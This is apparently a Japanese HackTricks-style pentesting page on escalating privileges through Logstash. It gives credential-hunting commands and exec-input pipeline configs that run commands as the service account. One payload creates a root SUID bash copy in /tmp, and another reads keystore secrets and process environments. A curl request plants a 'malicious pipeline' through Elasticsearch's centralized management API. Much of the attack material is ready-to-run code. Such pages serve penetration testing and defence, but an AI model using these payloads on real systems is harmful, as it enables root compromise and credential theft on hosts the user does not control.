# <span class="translation-source-anchor" id="logstash-privilege-escalation"></span>Logstashの権限昇格

{{#include ../../banners/hacktricks-training.md}}

## Logstash

Logstashは、**ログを収集、変換、配信**するために、**パイプライン**と呼ばれる仕組みを使用します。これらのパイプラインは、**入力**、**フィルター**、**出力**の各ステージで構成されます。<sup>[[4]](#references)</sup>Logstashが侵害されたマシン上で動作している場合、興味深い状況が生じます。

### <span class="translation-source-anchor" id="pipeline-configuration"></span>パイプラインの設定

DebianおよびRPMパッケージのインストールでは、パイプラインは **/etc/logstash/pipelines.yml**で設定され、パイプライン設定ファイルの場所が記載されています。他のディストリビューションでは、`pipelines.yml`はLogstashの`path.settings`ディレクトリに置かれます。<sup>[[5]](#references)[[6]](#references)</sup>

```yaml
# Define your pipelines here. Multiple pipelines can be defined.
# For details on multiple pipelines, refer to the documentation:
# https://www.elastic.co/guide/en/logstash/current/multiple-pipelines.html

- pipeline.id: main
  path.config: "/etc/logstash/conf.d/*.conf"
- pipeline.id: example
  path.config: "/usr/share/logstash/pipeline/1*.conf"
  pipeline.workers: 6
```

このファイルから、パイプライン設定を含む **.conf**ファイルの場所が分かります。**Elasticsearch出力**を使用している場合は、`user`/`password`、`cloud_auth`、または`api_key`の設定を確認してください。アカウントの実効権限はElasticsearch側で決まります。`path.config`のglobを指定すると、そのパイプラインに対して一致するすべてのファイルが読み込まれます。<sup>[[6]](#references)[[7]](#references)[[11]](#references)</sup>

Logstashを`pipelines.yml`の代わりに`-f <directory>`を指定して起動した場合は、`-f`が優先され、**そのディレクトリ内のすべてのファイルが辞書順に連結され、単一の設定として解析されます**。<sup>[[6]](#references)[[7]](#references)</sup>この仕様には、攻撃者にとって2つの意味があります。

- `000-input.conf`や`zzz-output.conf`のようなファイルを配置すると、最終的なパイプラインの組み立て方を変更できる
- 不正な形式のファイルがあると、連結後の設定の検証に失敗する可能性があります。再読み込み時、Logstashは以前のパイプラインを保持するため、自動再読み込みに頼る前にペイロードを検証してください。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="fast-enumeration-on-a-compromised-host"></span>侵害されたホストでの迅速な列挙

Logstashがインストールされているホストでは、まず次を確認します。

```bash
ps aux | grep -i logstash
systemctl cat logstash 2>/dev/null
cat /etc/logstash/pipelines.yml 2>/dev/null
cat /etc/logstash/logstash.yml 2>/dev/null
find /etc/logstash /usr/share/logstash -maxdepth 3 -type f \( -name '*.conf' -o -name 'logstash.yml' -o -name 'pipelines.yml' \) -ls
rg -n --hidden -S 'password|passwd|api[_-]?key|cloud_auth|ssl_keystore_password|truststore_password|user\s*=>|hosts\s*=>' /etc/logstash /usr/share/logstash 2>/dev/null
```

ローカルの監視APIに到達できるかどうかも確認してください。デフォルトでは**127.0.0.1:9600**で待ち受けており、通常はホストに侵入した後であれば十分です。<sup>[[8]](#references)</sup>

```bash
curl -s http://127.0.0.1:9600/?pretty
curl -s http://127.0.0.1:9600/_node/pipelines?pretty
curl -s http://127.0.0.1:9600/_node/stats/pipelines?pretty
```

これらのエンドポイントでは、パイプラインIDと設定、実行時メトリクス、設定再読み込みの成功・失敗カウンターを確認でき、変更が受け入れられたかどうかを判断するのに役立ちます。<sup>[[8]](#references)[[17]](#references)[[18]](#references)</sup>

回収した認証情報が**Elasticsearch**を対象としている場合は、[Elasticsearchに関するこちらの別ページ](../../network-services-pentesting/9200-pentesting-elasticsearch.md)を確認してください。

### <span class="translation-source-anchor" id="file-input-feeding-a-dynamic-command-output"></span>動的なコマンド出力につながるファイル入力

パイプライン設定は現在のユーザーには読み取り専用でも、その[ファイル入力](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-file)がユーザーの書き込み可能なパスを監視している場合があります。その入力から、[Grokによるフィールドの取得](https://www.elastic.co/docs/reference/logstash/plugins/plugins-filters-grok)を経て[exec出力](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-exec)に至るまで、読み込まれたパイプラインをたどってください。exec出力は`command`をシェル経由で実行し、シェルのメタ文字を無害化せずに`%{field}`の値を置換します。書き込み可能な入力パスが権限昇格につながるのは、実行中のサービスがより高い権限で動作しており、ユーザーのファイルが実際に監視対象の入力に取り込まれ、フィルターと出力条件によってその内容がコマンドフィールドに渡され、さらにその出力プラグインがインストールされ有効になっている場合に限られます。ディレクトリの検索・書き込み権限、ファイル入力の追跡状態、実効サービスアカウントをそれぞれ個別に確認してください。受動的な列挙中に、テストイベントを書き込んだり出力を呼び出したりしないでください。

### <span class="translation-source-anchor" id="privilege-escalation-via-writable-pipelines"></span>書き込み可能なパイプラインを利用した権限昇格

権限昇格を試みるには、まずLogstashサービスが実際にどのユーザーで実行されているかを特定してください。rootユーザーまたは**logstash**ユーザーだと決めつけないでください。以下の条件の**いずれか1つ**を満たしている必要があります。

- パイプラインの **.conf**ファイルへの**書き込み権限**がある**または**
- **/etc/logstash/pipelines.yml**ファイルでワイルドカードが使われており、その対象フォルダーへの書き込み権限がある。<sup>[[6]](#references)[[7]](#references)</sup>

さらに、以下の条件の**いずれか1つ**を満たす必要があります。

- Logstashサービスを再起動できる**または**
- **/etc/logstash/logstash.yml**ファイルで**config.reload.automatic: true**が設定されている。<sup>[[1]](#references)[[15]](#references)</sup>

設定でワイルドカードが使われている場合、そのワイルドカードに一致するファイルを作成するとコマンドを実行できます。<sup>[[7]](#references)[[9]](#references)</sup> たとえば:

```bash
input {
  exec {
    command => "whoami"
    interval => 120
  }
}

output {
  file {
    path => "/tmp/output.log"
    codec => rubydebug
  }
}
```

ここで、**interval**は秒単位の実行間隔を指定します。この例では、**whoami**コマンドが120秒ごとに実行され、出力が **/tmp/output.log**に書き込まれます。<sup>[[9]](#references)</sup>

**/etc/logstash/logstash.yml**で**config.reload.automatic: true**を設定すると、Logstashは再起動しなくても、新規または変更されたパイプライン設定を自動的に検出して適用します。<sup>[[1]](#references)[[15]](#references)</sup> ワイルドカードがない場合でも、既存の設定を変更できますが、サービスへの支障を避けるため注意が必要です。

### <span class="translation-source-anchor" id="more-reliable-pipeline-payloads"></span>より信頼性の高いパイプラインペイロード

`exec`入力プラグインは現在のリリースでも動作し、`interval`または`schedule`のいずれかが必要です。LogstashのJVMを**フォーク**して実行するため、メモリに余裕がない場合、ペイロードは何も実行されないまま失敗するのではなく、`ENOMEM`エラーになることがあります。<sup>[[9]](#references)</sup>

サービスにroot所有のSUIDファイルを作成できるだけの権限がある場合、実用的な権限昇格ペイロードとして、永続的に残る成果物を作成する方法があります。

```bash
input {
  exec {
    command => "cp /bin/bash /tmp/logroot && chown root:root /tmp/logroot && chmod 4755 /tmp/logroot"
    interval => 300
  }
}
output {
  null {}
}
```

再起動権限はないもののプロセスにシグナルを送れる場合、LogstashではUnix系システムで**SIGHUP**による再読み込みもサポートされています。<sup>[[1]](#references)</sup>

```bash
kill -SIGHUP $(pgrep -f logstash)
```

すべてのプラグインが再読み込みに対応しているわけではないので注意してください。たとえば、**stdin**入力は自動再読み込みを妨げるため、`config.reload.automatic`が常に変更を反映すると決めつけないでください。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="stealing-secrets-from-logstash"></span>Logstashからシークレットを盗み出す

コード実行だけに注目する前に、Logstashがすでにアクセスできるデータを収集してください。

- 認証情報は、`elasticsearch {}`出力、`http_poller`のURLや設定、JDBC入力、またはクラウド関連の設定に含まれている場合があります。これらのプラグインには、検索する価値のある認証情報フィールドがあります。<sup>[[11]](#references)[[12]](#references)[[13]](#references)</sup>
- セキュア設定は **`/etc/logstash/logstash.keystore`** または別の`path.settings`ディレクトリに保存されている場合があります。<sup>[[5]](#references)[[10]](#references)</sup>
- キーストアのパスワードは **`LOGSTASH_KEYSTORE_PASS`** を通じて渡されることがあり、RPM/DEBインストールでは、サービスの環境変数を **`/etc/sysconfig/logstash`** から読み込みます。<sup>[[10]](#references)</sup>
- `${VAR}`による環境変数の展開はLogstashの起動時に行われるため、サービスの環境を調べる価値があります。<sup>[[14]](#references)</sup>

役立つ確認項目：

```bash
ls -l /etc/logstash /etc/logstash/logstash.keystore 2>/dev/null
strings /etc/logstash/conf.d/*.conf 2>/dev/null | head
tr '\0' '\n' < /proc/$(pgrep -o -f logstash)/environ 2>/dev/null | sort
cat /etc/sysconfig/logstash 2>/dev/null
journalctl -u logstash --no-pager 2>/dev/null | tail -n 200
ls -lah /var/log/logstash 2>/dev/null
```

また、**CVE-2023-46672**では、特定の状況下でLogstashが、キーストアに保存され設定から参照されるシークレットを含む機密情報をログに記録していたことが明らかになったため、この点も確認する価値があります。該当する状況が当てはまる可能性がある場合は、古いLogstashログと`journald`の記録を確認してください。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="centralized-pipeline-management-abuse"></span>一元管理パイプラインの悪用

環境によっては、ホストはローカルの`.conf`ファイルに**まったく**依存しません。**`xpack.management.enabled: true`** が設定されている場合、LogstashはElasticsearch/Kibanaから一元管理されたパイプラインを取得できます。このモードを有効にすると、ローカルのパイプライン設定は信頼できる情報源ではなくなります。<sup>[[2]](#references)</sup>

つまり、別の攻撃経路が生まれます。

1. ローカルのLogstash設定、キーストア、またはログからElasticの認証情報を取得します。<sup>[[3]](#references)[[10]](#references)</sup>
2. そのアカウントに **`manage_logstash_pipelines`** クラスタ権限があるか確認します。<sup>[[16]](#references)</sup>
3. 一元管理されたパイプラインを作成または置き換え、次回のポーリング間隔でLogstashホストにペイロードを実行させます。<sup>[[2]](#references)[[16]](#references)</sup>

この機能で使用されるElasticsearch APIは次のとおりです。<sup>[[16]](#references)</sup>

```bash
curl -X PUT http://ELASTIC:9200/_logstash/pipeline/pwned \
  -H 'Content-Type: application/json' \
  -u user:password \
  -d '{
    "description": "malicious pipeline",
    "last_modified": "2026-01-02T02:50:51.250Z",
    "username": "user",
    "pipeline": "input { exec { command => \"id > /tmp/.ls-rce\" interval => 120 } } output { null {} }",
    "pipeline_metadata": {"type": "logstash_pipeline", "version": "1"},
    "pipeline_settings": {
      "pipeline.workers": 1,
      "pipeline.batch.size": 1,
      "pipeline.batch.delay": 50,
      "queue.type": "memory",
      "queue.max_bytes": "1gb",
      "queue.checkpoint.writes": 1024
    }
  }'
```

ローカルファイルが読み取り専用であっても、Logstashがリモートからパイプラインを取得するようすでに登録されている場合に、特に有効です。<sup>[[2]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Elasticドキュメント：設定ファイルの再読み込み](https://www.elastic.co/guide/en/logstash/8.19/reloading-config.html)
- [2] [Elasticドキュメント：一元管理パイプラインの設定](https://www.elastic.co/guide/en/logstash/8.19/configuring-centralized-pipelines.html)
- [3] [Logstash 8.11.1 セキュリティアップデート（ESA-2023-26）- CVE-2023-46672](https://discuss.elastic.co/t/logstash-8-11-1-security-update-esa-2023-26/347191)
- [4] [Elasticドキュメント：Logstashパイプラインの作成](https://www.elastic.co/docs/reference/logstash/creating-logstash-pipeline)
- [5] [Elasticドキュメント：Logstashのディレクトリ構成](https://www.elastic.co/docs/reference/logstash/dir-layout)
- [6] [Elasticドキュメント：複数のパイプライン](https://www.elastic.co/docs/reference/logstash/multiple-pipelines)
- [7] [Elasticドキュメント：コマンドラインからのLogstashの実行](https://www.elastic.co/docs/reference/logstash/running-logstash-command-line)
- [8] [Elasticドキュメント：APIを使用したLogstashの監視](https://www.elastic.co/docs/reference/logstash/monitoring-logstash)
- [9] [Elasticドキュメント：Exec入力プラグイン](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-exec)
- [10] [Elasticドキュメント：セキュア設定用Secretsキーストア](https://www.elastic.co/docs/reference/logstash/keystore)
- [11] [Elasticドキュメント：Elasticsearch出力プラグイン](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-elasticsearch)
- [12] [Elasticドキュメント：Http_poller入力プラグイン](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-http_poller)
- [13] [Elasticドキュメント：Jdbc入力プラグイン](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-jdbc)
- [14] [Elasticドキュメント：環境変数の使用](https://www.elastic.co/docs/reference/logstash/environment-variables)
- [15] [Elasticドキュメント：logstash.yml](https://www.elastic.co/docs/reference/logstash/logstash-settings-file)
- [16] [Elasticsearch API: Logstash パイプラインの作成または更新](https://www.elastic.co/docs/api/doc/elasticsearch/operation/operation-logstash-put-pipeline)
- [17] [Logstash API: パイプラインの設定を取得](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodeinfopipelines)
- [18] [Logstash API: パイプラインの統計情報を取得](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodestatspipelines)

{{#include ../../banners/hacktricks-training.md}}
